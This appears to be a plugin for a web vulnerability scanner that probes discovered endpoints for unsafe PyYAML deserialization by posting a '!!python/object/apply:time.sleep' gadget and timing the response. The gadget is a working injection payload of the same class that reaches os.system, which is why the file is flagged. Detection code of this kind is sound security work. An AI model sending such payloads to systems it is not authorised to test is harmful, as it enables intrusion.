import time
from concurrent.futures import ThreadPoolExecutor, as_completed

from webbuddy.sdk import Finding, Module, http

DELAY = 5
GADGET = f"!!python/object/apply:time.sleep [{DELAY}]"
YAML_HEADERS = {"Content-Type": "application/yaml"}
YAML_CONTENT_TYPES = ("application/yaml", "application/x-yaml", "text/yaml", "text/x-yaml")


@Module(dependencies=["passive-url-extract", "web-spider"],
        description="Tests for unsafe YAML deserialization (PyYAML yaml.load) via a safe time.sleep gadget")
def YamlHacking(target, context):
    if context.request and any(Kind in context.request.ContentType().lower() for Kind in YAML_CONTENT_TYPES):
        return CheckRequest(context.request, context.rate)
    return CheckGuessed(target, context)


def CheckRequest(request, rate):
    Baseline = time.time()
    BaselineResponse = http.Request(request.method, request.url, data=request.body, headers=request.headers, timeout=10, rate=rate)
    BaselineElapsed = time.time() - Baseline
    if not BaselineResponse.status:
        return []

    Start = time.time()
    http.Request(request.method, request.url, data=GADGET, headers=request.headers, timeout=DELAY + 8, rate=rate)
    Elapsed = time.time() - Start

    if Elapsed - BaselineElapsed > DELAY * 0.7:
        return [Finding("Unsafe YAML deserialization (PyYAML yaml.load)", request.url, severity="critical",
                        module="yaml-deserialization",
                        evidence=f"Replacing the request body with {GADGET!r} delayed the response by "
                                 f"{Elapsed - BaselineElapsed:.1f}s vs a {BaselineElapsed:.1f}s baseline -- "
                                 f"the server instantiated and called time.sleep() from document content, "
                                 f"the same class of gadget that reaches os.system/subprocess")]
    return []


def CheckGuessed(target, context):
    Url = target if target.startswith("http") else f"https://{target}"
    Endpoints = YamlUrls(target, context)[:10]
    if not Endpoints:
        return []

    Findings = []
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 10)) as Pool:
        Futures = {Pool.submit(ProbeEndpoint, Link, context.rate): Link for Link in Endpoints}
        for Future in as_completed(Futures):
            Url = Futures[Future]
            try:
                Hit = Future.result()
            except Exception:
                continue
            if Hit:
                Findings.append(Finding("Unsafe YAML deserialization (PyYAML yaml.load)", Url,
                                        severity="critical", module="yaml-deserialization", evidence=Hit))
    return Findings


def ProbeEndpoint(url, rate):
    Baseline = time.time()
    BaselineResponse = http.Post(url, "test: value", None, YAML_HEADERS, timeout=10, rate=rate)
    BaselineElapsed = time.time() - Baseline
    if not BaselineResponse.status:
        return None

    Start = time.time()
    http.Post(url, GADGET, None, YAML_HEADERS, timeout=DELAY + 8, rate=rate)
    Elapsed = time.time() - Start

    if Elapsed - BaselineElapsed > DELAY * 0.7:
        return (f"Posting {GADGET!r} as a YAML body delayed the response by "
                f"{Elapsed - BaselineElapsed:.1f}s vs a {BaselineElapsed:.1f}s baseline")
    return None


def YamlUrls(target, context):
    Seen, Out = set(), []
    for Link in [target] + context.Assets(kind="url", source=target) + context.Assets(kind="api_endpoint", source=target):
        Base = Link.split("?")[0]
        if Base not in Seen:
            Seen.add(Base)
            Out.append(Base)
    return Out
